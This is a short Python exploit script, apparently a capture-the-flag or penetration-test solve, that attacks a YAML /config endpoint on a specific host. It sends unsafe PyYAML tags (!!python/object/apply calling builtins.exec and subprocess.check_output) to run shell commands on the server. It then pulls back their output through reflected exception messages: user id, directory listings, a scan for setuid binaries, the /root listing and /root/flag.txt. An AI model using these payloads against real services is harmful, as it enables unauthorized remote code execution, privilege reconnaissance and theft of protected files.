import json, urllib.request, traceback, time

BASE='https://e144b6e1-6cb8-43e4-a1eb-527ca522abe4.redx.site'
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
out=[]
def log(k,v=''):
    out.append(k+'='+ (v if isinstance(v,str) else json.dumps(v)))
def raw(method, path, data=None, ctype='application/x-yaml'):
    h={'User-Agent':UA}
    if data is not None and isinstance(data,str): data=data.encode()
    if data is not None and ctype: h['Content-Type']=ctype
    r=urllib.request.Request(BASE+path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=60) as resp:
            return resp.status, resp.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8','replace')[:6000]
    except Exception as e:
        return -1, 'ERR '+repr(e)
def ypost(y):
    s,b=raw('POST','/config', y)
    return f"{s} {b[:5000]!r}"
def exfil_raise(pycmd):
    # raise Exception(<pycmd result as str>) -> hope error is reflected
    inner = "raise Exception(str(%s))" % pycmd
    return '!!python/object/apply:builtins.exec [%s]\n' % json.dumps(inner)
try:
    # 0. liveness
    s,b=raw('GET','/',ctype=None)
    log('LIVE', f"{s} len={len(b)} frp404={'powered by' in b and 'frp' in b}")
    # 1. error reflection test
    log('RAISE_MARKER', ypost(exfil_raise("'PTMARKER42'")))
    # 2. failing subprocess -> CalledProcessError reflected?
    log('CPE', ypost('!!python/object/apply:subprocess.check_output [["sh","-c","echo PTOUT; exit 3"]]\n'))
    # 3. recon via raise
    log('RECON', ypost(exfil_raise("__import__('subprocess').check_output(['sh','-c','id; echo ---; ls -la /app; echo ---; ls -la /app/* 2>/dev/null | head -60; echo ---; find / -perm -4000 -type f -not -path \"/proc/*\" -not -path \"/sys/*\" 2>/dev/null; echo ---; ls -la /root/ 2>&1; echo ---; cat /root/flag.txt 2>&1']).decode()")))
except Exception:
    out.append('FATAL '+traceback.format_exc())
open('pt-solve.txt','w').write('\n\n'.join(out))
